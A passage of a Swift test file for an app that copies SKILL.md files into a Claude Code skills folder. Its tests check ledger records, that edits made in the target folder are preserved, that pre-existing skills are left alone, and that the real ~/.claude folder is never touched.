        #expect(try bench.ledger.isEnabled("claude-code") && bench.ledger.record(skill: "client-report", target: "claude-code") == nil)
        // Put back by the person's own press.
        #expect(try bench.copies.update(report, target: "claude-code") == .copied)
        // An edit over there stays, and so does its record.
        try bench.write("client-report/SKILL.md", "edited over there\n", in: bench.claude)
        #expect(try !bench.copies.remove("client-report", target: "claude-code"))
        #expect(bench.text(bench.there()) == "edited over there\n")
        #expect(try bench.ledger.record(skill: "client-report", target: "claude-code") != nil)
        // One that was there before Context is not Context's to take.
        try bench.write("mine/SKILL.md", "mine\n", in: bench.claude)
        #expect(try !bench.copies.remove("mine", target: "claude-code"))
        #expect(bench.text(bench.there("mine")) == "mine\n")
    }

    // Proof: tests never touch the real ~/.claude.
    @Test func theRealClaudeFolderIsNeverTouched() throws {
        let real = ClaudeCodeSkillTarget.defaultRoot
        #expect(real.path.hasSuffix("/.claude/skills"))
        func listing() -> [String]? { try? FileManager.default.contentsOfDirectory(atPath: real.path).sorted() }
        let before = listing()
        let bench = try Bench()
        let skill = try bench.skill()
        try bench.copies.setEnabled("claude-code", true)
        _ = bench.copies.sync(skill)
        try bench.copies.setEnabled("claude-code", false)
        for target in bench.copies.targets {
            #expect(target.skillsRoot.path.hasPrefix(bench.root.path))
            #expect(!target.skillsRoot.path.hasPrefix(real.deletingLastPathComponent().path))
        }
        #expect(listing() == before)
    }

    @Test func claudeCodeIsAHarnessConnectorButNotForProjectContext() async throws {
        let target = ClaudeCodeSkillTarget(skillsRoot: FileManager.default.temporaryDirectory.appendingPathComponent("x"))
        #expect(target.kind == .claudeCode)
        #expect(target.id == "claude-code")
        #expect((target as any HarnessConnector).kind == .claudeCode)
    }
}
